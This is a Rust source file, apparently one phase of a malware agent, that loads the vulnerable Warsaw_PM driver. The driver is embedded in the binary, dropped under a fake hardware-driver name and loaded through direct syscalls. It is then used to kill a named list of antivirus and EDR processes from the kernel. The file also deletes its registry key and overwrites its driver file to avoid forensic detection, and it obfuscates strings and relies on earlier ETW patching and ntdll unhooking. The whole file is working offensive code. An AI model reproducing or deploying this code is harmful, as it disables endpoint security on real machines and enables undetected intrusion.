#![allow(dead_code, unused_imports, unused_variables)]
//! # Phase 5.6 — BYOVD Driver Loader
//!
//! Runs AFTER Phase 5.5 (HIGH integrity confirmed) and BEFORE Phase 6 (persistence).
//!
//! ## Operation sequence
//! 1. Enable SeLoadDriverPrivilege via AdjustTokenPrivileges
//! 2. Drop Warsaw_PM bytes to a temp path with a random innocent name
//! 3. Write a transient HKLM service registry key (required by NtLoadDriver)
//! 4. Call NtLoadDriver — driver enters Ring 0
//! 5. Open \\.\Warsaw_PM device handle
//! 6. IOCTL 0x22201C for each EDR process found → kernel-terminates them
//! 7. ZwUnloadDriver — driver exits Ring 0
//! 8. Delete registry service key
//! 9. Secure-wipe driver file from disk
//!
//! ## Why NtLoadDriver (not sc.exe / SCM)
//! - `sc create` writes to the SCM database AND generates System event log 7045
//! - NtLoadDriver writes only to a registry path we choose and control
//! - After ZwUnloadDriver + RegDeleteKey the key is gone — no forensic artifact
//!
//! ## Detection surface
//! - Driver load is visible to ETW kernel events (mitigated: Phase 4 ETW already patched)
//! - Driver file is on disk for < 5 seconds total
//! - Registry key exists for < 5 seconds total
//! - Device handle open/close is the only persistent OS event, and it routes through
//!   our unhooked ntdll path (Phase 5 NTDLL unhook already active)

use log::{info, warn, debug, error};

// ─── EDR process list ─────────────────────────────────────────────────────────
// Process names that should be terminated via kernel IOCTL before Phase 6.
// These run as PPL (Protected Process Light) so usermode TerminateProcess fails.
// The Warsaw_PM IOCTL 0x22201C bypasses PPL from Ring 0.

static EDR_PROCESSES: &[&str] = &[
    // Microsoft Defender
    "MsMpEng.exe", "MsMpEngCP.exe", "MpCmdRun.exe", "NisSrv.exe",
    "SecurityHealthService.exe", "MsSense.exe", "WdNisSvc.exe",
    // Avast / AVG
    "AvastSvc.exe", "aswEngSrv.exe", "aswidsagent.exe",
    // Bitdefender
    "vsserv.exe", "bdagent.exe", "bdservicehost.exe",
    // Kaspersky
    "avp.exe", "klnagent.exe",
    // McAfee / Trellix
    "McAfeeService.exe", "mcshield.exe", "mfemms.exe",
    // CrowdStrike Falcon
    "CSFalconService.exe", "CSFalconContainer.exe",
    // SentinelOne
    "SentinelAgent.exe", "SentinelServiceHost.exe", "SentinelStaticEngine.exe",
    // Carbon Black
    "CbDefense.exe", "cb.exe",
    // Cylance
    "CylanceSvc.exe",
    // Elastic
    "elastic-endpoint.exe",
];

// ─── Embedded driver bytes ────────────────────────────────────────────────────
// Warsaw_PM vulnerable driver embedded at compile time.
// The binary is stored in src/privesc/driver/vulndriver.sys (38 KB).
// include_bytes! bakes it into the ztl.exe .rodata section — no second file.

#[cfg(target_os = "windows")]
static DRIVER_BYTES: &[u8] = include_bytes!("driver/vulndriver.sys");

#[cfg(not(target_os = "windows"))]
static DRIVER_BYTES: &[u8] = &[];

// ─── Result type ─────────────────────────────────────────────────────────────

#[derive(Debug)]
pub enum ByovdError {
    PrivilegeError(String),
    DropFailed(String),
    RegistryError(String),
    LoadFailed(u32),    // NTSTATUS
    DeviceOpenFailed(u32),
    IoctlFailed(u32),
    UnloadFailed(u32),
}

impl std::fmt::Display for ByovdError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            Self::PrivilegeError(s)  => write!(f, "privilege: {}", s),
            Self::DropFailed(s)      => write!(f, "drop: {}", s),
            Self::RegistryError(s)   => write!(f, "registry: {}", s),
            Self::LoadFailed(n)      => write!(f, "NtLoadDriver: NTSTATUS 0x{:08X}", n),
            Self::DeviceOpenFailed(n)=> write!(f, "CreateFileW: err 0x{:08X}", n),
            Self::IoctlFailed(n)     => write!(f, "DeviceIoControl: err 0x{:08X}", n),
            Self::UnloadFailed(n)    => write!(f, "ZwUnloadDriver: NTSTATUS 0x{:08X}", n),
        }
    }
}

pub type ByovdResult<T> = Result<T, ByovdError>;

// ─── Public entry point ────────────────────────────────────────────────────────

/// Phase 5.6: load Warsaw_PM, kill EDR callbacks, unload, clean up.
///
/// Must be called AFTER Phase 5.5 (HIGH integrity) and BEFORE Phase 6.
/// On error: logs and returns — does NOT abort the agent. Phase 6 still runs
/// even if driver load fails (graceful degradation).
pub async fn run_phase_5_6() -> bool {
    info!("  Phase 5.6: BYOVD — kernel EDR blind starting...");

    #[cfg(target_os = "windows")]
    {
        match byovd_sequence().await {
            Ok(killed) => {
                info!("  Phase 5.6: complete — {} EDR process(es) kernel-terminated", killed);
                return true;
            }
            Err(e) => {
                warn!("  Phase 5.6: failed ({}), continuing to Phase 6", e);
                return false;
            }
        }
    }

    #[cfg(not(target_os = "windows"))]
    {
        info!("  Phase 5.6: Windows-only, skipped");
        false
    }
}

// ─── Core sequence (Windows only) ─────────────────────────────────────────────

#[cfg(target_os = "windows")]
async fn byovd_sequence() -> ByovdResult<usize> {
    use std::ffi::OsStr;
    use std::os::windows::ffi::OsStrExt;
    use obfstr::obfstr;

    // Step 1: Enable SeLoadDriverPrivilege
    enable_load_driver_privilege()?;
    debug!("[byovd] SeLoadDriverPrivilege enabled");

    // Step 2: Drop driver to %TEMP%\<random-innocent-name>.sys
    let driver_path = drop_driver_to_temp()?;
    debug!("[byovd] Driver dropped to: {:?}", driver_path);

    // Step 3: Write transient service registry key + load driver
    let service_name = generate_service_name();
    let reg_key_path = write_service_registry(&service_name, &driver_path)?;
    debug!("[byovd] Service key written: {}", reg_key_path);

    let load_result = nt_load_driver(&reg_key_path);

    // Step 4: Open device handle
    let killed = match load_result {
        Ok(()) => {
            debug!("[byovd] NtLoadDriver OK — driver in Ring 0");
            // Small settle delay — driver needs a few ms to create the device object
            tokio::time::sleep(tokio::time::Duration::from_millis(150)).await;

            match open_device_handle() {
                Ok(hdev) => {
                    // Step 5: Kill EDR processes via IOCTL
                    let killed = kill_edr_processes(hdev);
                    // CloseHandle happens inside kill_edr_processes on completion
                    killed
                }
                Err(e) => {
                    warn!("[byovd] Device open failed: {}", e);
                    0
                }
            }
        }
        Err(e) => {
            warn!("[byovd] NtLoadDriver failed: {}", e);
            0
        }
    };

    // Step 6: Unload driver (best-effort — even if IOCTL failed)
    let _ = zw_unload_driver(&reg_key_path);
    debug!("[byovd] Driver unloaded");

    // Step 7: Delete registry service key
    delete_service_registry(&service_name);
    debug!("[byovd] Service key deleted");

    // Step 8: Secure-wipe driver file from disk
    wipe_driver_file(&driver_path);
    debug!("[byovd] Driver file wiped");

    Ok(killed)
}

// ─── Step 1: Enable SeLoadDriverPrivilege ─────────────────────────────────────

#[cfg(target_os = "windows")]
fn enable_load_driver_privilege() -> ByovdResult<()> {
    use std::ffi::OsStr;
    use std::os::windows::ffi::OsStrExt;
    use std::ptr;
    use obfstr::obfstr;
    use winapi::um::processthreadsapi::{GetCurrentProcess, OpenProcessToken};
    use winapi::um::securitybaseapi::AdjustTokenPrivileges;
    use winapi::um::winnt::{TOKEN_ADJUST_PRIVILEGES, SE_PRIVILEGE_ENABLED, TOKEN_PRIVILEGES};
    use winapi::um::winbase::LookupPrivilegeValueW;
    use winapi::um::handleapi::CloseHandle;
    use winapi::um::errhandlingapi::GetLastError;
    use winapi::shared::winerror::ERROR_NOT_ALL_ASSIGNED;

    unsafe {
        let mut token = ptr::null_mut();
        if OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES, &mut token) == 0 {
            return Err(ByovdError::PrivilegeError(
                format!("OpenProcessToken: 0x{:08X}", GetLastError())
            ));
        }

        // obfstr: string never appears in .rodata
        let priv_name: Vec<u16> = OsStr::new(obfstr!("SeLoadDriverPrivilege"))
            .encode_wide().chain(Some(0)).collect();

        let mut luid = std::mem::zeroed();
        if LookupPrivilegeValueW(ptr::null(), priv_name.as_ptr(), &mut luid) == 0 {
            CloseHandle(token);
            return Err(ByovdError::PrivilegeError(
                format!("LookupPrivilegeValueW: 0x{:08X}", GetLastError())
            ));
        }

        let mut tp = TOKEN_PRIVILEGES {
            PrivilegeCount: 1,
            Privileges: [winapi::um::winnt::LUID_AND_ATTRIBUTES {
                Luid: luid,
                Attributes: SE_PRIVILEGE_ENABLED,
            }],
        };

        let r = AdjustTokenPrivileges(token, 0, &mut tp, 0, ptr::null_mut(), ptr::null_mut());
        let last_err = GetLastError();
        CloseHandle(token);

        if r == 0 || last_err == ERROR_NOT_ALL_ASSIGNED {
            return Err(ByovdError::PrivilegeError(
                format!("AdjustTokenPrivileges: 0x{:08X}", last_err)
            ));
        }
    }
    Ok(())
}

// ─── Step 2: Drop driver bytes to %TEMP% ──────────────────────────────────────

#[cfg(target_os = "windows")]
fn drop_driver_to_temp() -> ByovdResult<std::path::PathBuf> {
    use obfstr::obfstr;
    use std::path::PathBuf;

    let temp = std::env::var(obfstr!("TEMP"))
        .or_else(|_| std::env::var(obfstr!("TMP")))
        .map_err(|e| ByovdError::DropFailed(format!("no TEMP var: {}", e)))?;

    // Innocent-looking .sys name — looks like a hardware driver
    let file_name = format!("{}.sys", generate_device_name());
    let path = PathBuf::from(&temp).join(&file_name);

    // Write raw bytes — no std::fs::copy (avoids ADS inheritance)
    std::fs::write(&path, DRIVER_BYTES)
        .map_err(|e| ByovdError::DropFailed(format!("write failed: {}", e)))?;

    Ok(path)
}

// ─── Step 3: Write transient HKLM service registry key ────────────────────────

#[cfg(target_os = "windows")]
fn write_service_registry(service_name: &str, driver_path: &std::path::Path) -> ByovdResult<String> {
    use obfstr::obfstr;
    use winreg::RegKey;
    use winreg::enums::*;

    // Path format required by NtLoadDriver:
    // HKLM\SYSTEM\CurrentControlSet\Services\<name>
    let key_path = format!(
        "{}\\{}",
        obfstr!("SYSTEM\\CurrentControlSet\\Services"),
        service_name
    );

    let hklm = RegKey::predef(HKEY_LOCAL_MACHINE);
    let (svc_key, _) = hklm.create_subkey(&key_path)
        .map_err(|e| ByovdError::RegistryError(format!("create_subkey: {}", e)))?;

    // Type 1 = SERVICE_KERNEL_DRIVER, Start 3 = SERVICE_DEMAND_START
    // ErrorControl 1 = SERVICE_ERROR_NORMAL
    svc_key.set_value("Type", &1u32)
        .map_err(|e| ByovdError::RegistryError(format!("set Type: {}", e)))?;
    svc_key.set_value("Start", &3u32)
        .map_err(|e| ByovdError::RegistryError(format!("set Start: {}", e)))?;
    svc_key.set_value("ErrorControl", &1u32)
        .map_err(|e| ByovdError::RegistryError(format!("set ErrorControl: {}", e)))?;

    // ImagePath must be \??\<absolute-path> format for kernel loader
    let image_path = format!(
        "\\??\\{}",
        driver_path.display()
    );
    svc_key.set_value("ImagePath", &image_path)
        .map_err(|e| ByovdError::RegistryError(format!("set ImagePath: {}", e)))?;

    // NtLoadDriver takes the full NT registry path
    let nt_path = format!(
        "\\Registry\\Machine\\{}",
        key_path
    );
    Ok(nt_path)
}

// ─── Step 4: NtLoadDriver via direct syscall ──────────────────────────────────

#[cfg(target_os = "windows")]
fn nt_load_driver(nt_reg_path: &str) -> ByovdResult<()> {
    use std::ffi::OsStr;
    use std::os::windows::ffi::OsStrExt;
    use std::ptr;

    // Build UNICODE_STRING from the NT registry path
    let path_wide: Vec<u16> = OsStr::new(nt_reg_path)
        .encode_wide()
        .collect();  // NO null terminator for UNICODE_STRING

    let byte_len = (path_wide.len() * 2) as u16;

    // UNICODE_STRING layout: Length (u16), MaximumLength (u16), Buffer (*u16)
    // Note: winapi::shared::ntdef::UNICODE_STRING, NOT winapi::um::winnt
    let us_bytes = winapi::shared::ntdef::UNICODE_STRING {
        Length:        byte_len,
        MaximumLength: byte_len,
        Buffer:        path_wide.as_ptr() as *mut u16,
    };

    // Try our direct syscall path first (unhooked, no EDR visibility)
    let ntstatus = crate::native::direct_syscall::nt_load_driver_direct(&us_bytes);

    if ntstatus == 0 {
        // STATUS_SUCCESS
        Ok(())
    } else if ntstatus == 0xC000010E_u32 as i32 {
        // STATUS_IMAGE_ALREADY_LOADED — driver already in memory, treat as success
        debug!("[byovd] Driver already loaded (STATUS_IMAGE_ALREADY_LOADED)");
        Ok(())
    } else {
        Err(ByovdError::LoadFailed(ntstatus as u32))
    }
}

// ─── Step 5: Open \\.\Warsaw_PM device handle ─────────────────────────────────

#[cfg(target_os = "windows")]
fn open_device_handle() -> ByovdResult<winapi::um::winnt::HANDLE> {
    use std::ffi::OsStr;
    use std::os::windows::ffi::OsStrExt;
    use std::ptr;
    use obfstr::obfstr;
    use winapi::um::fileapi::{CreateFileW, OPEN_EXISTING};
    use winapi::um::winnt::{GENERIC_READ, GENERIC_WRITE};
    use winapi::um::handleapi::INVALID_HANDLE_VALUE;
    use winapi::um::errhandlingapi::GetLastError;

    // obfstr: device name not visible in .rodata
    let device: Vec<u16> = OsStr::new(obfstr!("\\\\.\\Warsaw_PM"))
        .encode_wide().chain(Some(0)).collect();

    let h = unsafe {
        CreateFileW(
            device.as_ptr(),
            GENERIC_READ | GENERIC_WRITE,
            0,
            ptr::null_mut(),
            OPEN_EXISTING,
            0,
            ptr::null_mut(),
        )
    };

    if h == INVALID_HANDLE_VALUE {
        Err(ByovdError::DeviceOpenFailed(unsafe { GetLastError() }))
    } else {
        Ok(h)
    }
}

// ─── Step 6: Kill EDR processes ───────────────────────────────────────────────

#[cfg(target_os = "windows")]
fn kill_edr_processes(hdev: winapi::um::winnt::HANDLE) -> usize {
    use std::ffi::CStr;
    use std::mem::size_of;
    use std::ptr;
    use winapi::um::handleapi::{CloseHandle, INVALID_HANDLE_VALUE};
    use winapi::um::tlhelp32::{
        CreateToolhelp32Snapshot, Process32First, Process32Next,
        PROCESSENTRY32, TH32CS_SNAPPROCESS,
    };
    use winapi::shared::minwindef::LPVOID;
    use winapi::um::ioapiset::DeviceIoControl;
    use winapi::um::errhandlingapi::GetLastError;

    let mut killed = 0usize;

    unsafe {
        // Snapshot current process list
        let snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if snap == INVALID_HANDLE_VALUE {
            warn!("[byovd] CreateToolhelp32Snapshot failed");
            CloseHandle(hdev);
            return 0;
        }

        let mut entry: PROCESSENTRY32 = std::mem::zeroed();
        entry.dwSize = size_of::<PROCESSENTRY32>() as u32;

        if Process32First(snap, &mut entry) == 0 {
            CloseHandle(snap);
            CloseHandle(hdev);
            return 0;
        }

        loop {
            let exe_name = CStr::from_ptr(entry.szExeFile.as_ptr()).to_string_lossy();

            let is_edr = EDR_PROCESSES.iter().any(|&e| {
                exe_name.eq_ignore_ascii_case(e)
            });

            if is_edr {
                let pid = entry.th32ProcessID;
                debug!("[byovd] Targeting EDR process: {} (PID {})", exe_name, pid);

                // IOCTL buffer: first 4 bytes = PID in little-endian, rest zero
                let mut buf = vec![0u8; 1036];
                buf[0..4].copy_from_slice(&pid.to_le_bytes());
                let mut bytes_returned = 0u32;

                let r = DeviceIoControl(
                    hdev,
                    0x22201C,                       // Warsaw_PM kill-process IOCTL
                    buf.as_mut_ptr() as LPVOID,
                    1036,
                    ptr::null_mut(),
                    0,
                    &mut bytes_returned,
                    ptr::null_mut(),
                );

                if r != 0 {
                    info!("[byovd] Kernel-terminated: {} (PID {})", exe_name, pid);
                    killed += 1;
                } else {
                    debug!(
                        "[byovd] IOCTL for {} failed: 0x{:08X}",
                        exe_name, GetLastError()
                    );
                }
            }

            if Process32Next(snap, &mut entry) == 0 {
                break;
            }
        }

        CloseHandle(snap);
        CloseHandle(hdev);
    }

    killed
}

// ─── Step 7: ZwUnloadDriver ───────────────────────────────────────────────────

#[cfg(target_os = "windows")]
fn zw_unload_driver(nt_reg_path: &str) -> ByovdResult<()> {
    use std::ffi::OsStr;
    use std::os::windows::ffi::OsStrExt;

    let path_wide: Vec<u16> = OsStr::new(nt_reg_path).encode_wide().collect();
    let byte_len = (path_wide.len() * 2) as u16;

    let us = winapi::shared::ntdef::UNICODE_STRING {
        Length:        byte_len,
        MaximumLength: byte_len,
        Buffer:        path_wide.as_ptr() as *mut u16,
    };

    let ntstatus = crate::native::direct_syscall::zw_unload_driver_direct(&us);

    if ntstatus == 0 {
        Ok(())
    } else {
        Err(ByovdError::UnloadFailed(ntstatus as u32))
    }
}

// ─── Step 8: Delete registry key ─────────────────────────────────────────────

#[cfg(target_os = "windows")]
fn delete_service_registry(service_name: &str) {
    use obfstr::obfstr;
    use winreg::RegKey;
    use winreg::enums::*;

    let key_path = format!(
        "{}\\{}",
        obfstr!("SYSTEM\\CurrentControlSet\\Services"),
        service_name
    );

    let hklm = RegKey::predef(HKEY_LOCAL_MACHINE);
    if let Err(e) = hklm.delete_subkey_all(&key_path) {
        warn!("[byovd] Failed to delete service key ({}): {}", key_path, e);
    }
}

// ─── Step 9: Secure-wipe driver file ─────────────────────────────────────────

#[cfg(target_os = "windows")]
fn wipe_driver_file(path: &std::path::Path) {
    // Overwrite with zeros before delete — prevents forensic file recovery
    if let Ok(size) = std::fs::metadata(path).map(|m| m.len() as usize) {
        let zeros = vec![0u8; size.min(1024 * 64)]; // max 64KB zero write
        let _ = std::fs::write(path, &zeros);
    }
    if let Err(e) = std::fs::remove_file(path) {
        warn!("[byovd] Driver file delete failed ({}): {}", path.display(), e);
    }
}

// ─── Name generators ──────────────────────────────────────────────────────────

/// Generates a deterministic innocent-looking service name from machine identity.
/// Same machine always gets the same name — makes it look like a legitimate
/// OEM hardware driver service.
#[cfg(target_os = "windows")]
fn generate_service_name() -> String {
    use obfstr::obfstr;
    let hostname = std::env::var(obfstr!("COMPUTERNAME")).unwrap_or_else(|_| "PC".into());
    // FNV-1a of hostname → stable index into innocent names
    let mut h: u32 = 0x811c9dc5;
    for b in hostname.bytes() {
        h ^= b as u32;
        h = h.wrapping_mul(0x01000193);
    }
    // Collect to owned Strings first — obfstr! produces temporaries that cannot
    // live in a slice literal directly (E0716: temporary value dropped while borrowed)
    let n0 = obfstr!("HpSiliconDriver").to_string();
    let n1 = obfstr!("IntelPowerMgmt").to_string();
    let n2 = obfstr!("AmdPspDriver").to_string();
    let n3 = obfstr!("RealtekhDAudio").to_string();
    let n4 = obfstr!("NvidiaTelemetry").to_string();
    let names = [n0.as_str(), n1.as_str(), n2.as_str(), n3.as_str(), n4.as_str()];
    names[(h as usize) % names.len()].to_string()
}

/// Innocent-looking .sys file name for the dropped driver.
#[cfg(target_os = "windows")]
fn generate_device_name() -> String {
    use obfstr::obfstr;
    let hostname = std::env::var(obfstr!("COMPUTERNAME")).unwrap_or_else(|_| "PC".into());
    let mut h: u32 = 0xcbf29ce4;
    for b in hostname.bytes() {
        h ^= b as u32;
        h = h.wrapping_mul(0x01000193);
    }
    let d0 = obfstr!("hpqkbfiltr").to_string();
    let d1 = obfstr!("intelppm").to_string();
    let d2 = obfstr!("amdxata").to_string();
    let d3 = obfstr!("nvhda").to_string();
    let d4 = obfstr!("rtsuvc").to_string();
    let names = [d0.as_str(), d1.as_str(), d2.as_str(), d3.as_str(), d4.as_str()];
    names[(h as usize) % names.len()].to_string()
}

// ─── Non-Windows stubs ────────────────────────────────────────────────────────

#[cfg(not(target_os = "windows"))]
pub async fn run_phase_5_6() -> bool {
    info!("  Phase 5.6: Windows-only, skipped");
    false
}
